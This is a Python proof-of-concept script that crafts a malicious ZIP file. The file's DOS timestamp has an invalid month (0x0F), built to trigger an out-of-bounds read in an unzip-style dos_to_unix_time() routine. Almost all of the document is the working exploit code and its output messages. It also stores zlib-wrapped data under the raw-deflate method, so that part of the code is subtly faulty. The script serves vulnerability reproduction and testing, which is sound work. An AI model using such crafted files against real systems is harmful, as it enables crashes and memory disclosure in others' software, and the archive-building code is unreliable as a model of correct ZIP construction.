#!/usr/bin/env python3
"""
Craft a malicious ZIP file to trigger out-of-bounds read in dos_to_unix_time()

The vulnerability is in fileio.c:
- ydays array has 13 elements (indices 0-12)
- Month is extracted as: mo = ((dosdatetime >> 21) & 0x0f) - 1
- If month bits are 0x0F, then mo = 14, causing out-of-bounds read at ydays[14]

DOS datetime format (32 bits):
- Bits 0-4:   Seconds/2 (0-29)
- Bits 5-10:  Minutes (0-59)
- Bits 11-15: Hours (0-23)
- Bits 16-20: Day (1-31)
- Bits 21-24: Month (1-12) <- We'll use 0x0F (15) here
- Bits 25-31: Year from 1980 (0-127)
"""

import struct
import zlib
import os

def create_dos_datetime_with_invalid_month():
    """Create a DOS datetime with month = 0x0F to trigger out-of-bounds read"""
    # Set month to 0x0F (15) - maximum 4-bit value
    # This will cause mo = 14 after subtraction, triggering OOB read
    month = 0x0F   # 15 - invalid month (valid is 1-12)
    day = 1        # Valid day
    year = 20      # 2000 (1980 + 20)
    hour = 12
    minute = 0
    second = 0
    
    dos_date = (year << 9) | (month << 5) | day
    dos_time = (hour << 11) | (minute << 5) | (second // 2)
    
    # Combine into 32-bit DOS datetime (time in lower 16 bits, date in upper 16 bits)
    dos_datetime = (dos_date << 16) | dos_time
    
    print(f"Crafted DOS datetime: 0x{dos_datetime:08x}")
    print(f"  Year: {year + 1980}")
    print(f"  Month: {month} (INVALID - should be 1-12)")
    print(f"  Day: {day}")
    print(f"  Hour: {hour}")
    print(f"  Minute: {minute}")
    print(f"  Second: {second}")
    
    return dos_datetime

def create_malicious_zip(filename):
    """Create a ZIP file with invalid DOS datetime to trigger the vulnerability"""
    
    # File content
    file_content = b"Test content for vulnerability trigger\n"
    file_name = b"test.txt"
    
    # Compress the file content
    compressed_data = zlib.compress(file_content)
    crc32_value = zlib.crc32(file_content) & 0xffffffff
    
    # Get the crafted DOS datetime with invalid month
    dos_datetime = create_dos_datetime_with_invalid_month()
    
    # Local file header signature
    local_header_sig = 0x04034b50
    
    # Build local file header
    local_header = struct.pack('<I', local_header_sig)  # Signature
    local_header += struct.pack('<H', 20)                # Version needed (2.0)
    local_header += struct.pack('<H', 0)                 # General purpose bit flag
    local_header += struct.pack('<H', 8)                 # Compression method (deflate)
    local_header += struct.pack('<I', dos_datetime)      # DOS datetime with INVALID month
    local_header += struct.pack('<I', crc32_value)       # CRC-32
    local_header += struct.pack('<I', len(compressed_data))  # Compressed size
    local_header += struct.pack('<I', len(file_content))     # Uncompressed size
    local_header += struct.pack('<H', len(file_name))    # File name length
    local_header += struct.pack('<H', 0)                 # Extra field length
    local_header += file_name                             # File name
    
    # Central directory header signature
    central_dir_sig = 0x02014b50
    
    # Build central directory header
    central_header = struct.pack('<I', central_dir_sig)  # Signature
    central_header += struct.pack('<H', 20)               # Version made by
    central_header += struct.pack('<H', 20)               # Version needed
    central_header += struct.pack('<H', 0)                # General purpose bit flag
    central_header += struct.pack('<H', 8)                # Compression method
    central_header += struct.pack('<I', dos_datetime)     # DOS datetime with INVALID month
    central_header += struct.pack('<I', crc32_value)      # CRC-32
    central_header += struct.pack('<I', len(compressed_data))  # Compressed size
    central_header += struct.pack('<I', len(file_content))     # Uncompressed size
    central_header += struct.pack('<H', len(file_name))   # File name length
    central_header += struct.pack('<H', 0)                # Extra field length
    central_header += struct.pack('<H', 0)                # File comment length
    central_header += struct.pack('<H', 0)                # Disk number start
    central_header += struct.pack('<H', 0)                # Internal file attributes
    central_header += struct.pack('<I', 0o644 << 16)      # External file attributes
    central_header += struct.pack('<I', 0)                # Relative offset of local header
    central_header += file_name                            # File name
    
    # End of central directory record
    eocd_sig = 0x06054b50
    local_header_offset = 0
    central_dir_offset = len(local_header) + len(compressed_data)
    central_dir_size = len(central_header)
    
    eocd = struct.pack('<I', eocd_sig)            # Signature
    eocd += struct.pack('<H', 0)                   # Disk number
    eocd += struct.pack('<H', 0)                   # Disk where central dir starts
    eocd += struct.pack('<H', 1)                   # Number of central dir records on this disk
    eocd += struct.pack('<H', 1)                   # Total number of central dir records
    eocd += struct.pack('<I', central_dir_size)    # Size of central directory
    eocd += struct.pack('<I', central_dir_offset)  # Offset of central directory
    eocd += struct.pack('<H', 0)                   # ZIP file comment length
    
    # Write the ZIP file
    with open(filename, 'wb') as f:
        f.write(local_header)
        f.write(compressed_data)
        f.write(central_header)
        f.write(eocd)
    
    print(f"\n[+] Malicious ZIP file created: {filename}")
    print(f"[+] File size: {os.path.getsize(filename)} bytes")
    print(f"\n[!] This ZIP file contains an invalid month field (0x0F = 15)")
    print(f"[!] When unzipped, it will trigger an out-of-bounds read in dos_to_unix_time()")
    print(f"[!] The ydays[14] access will read beyond the 13-element array")

if __name__ == "__main__":
    create_malicious_zip("exploit.zip")
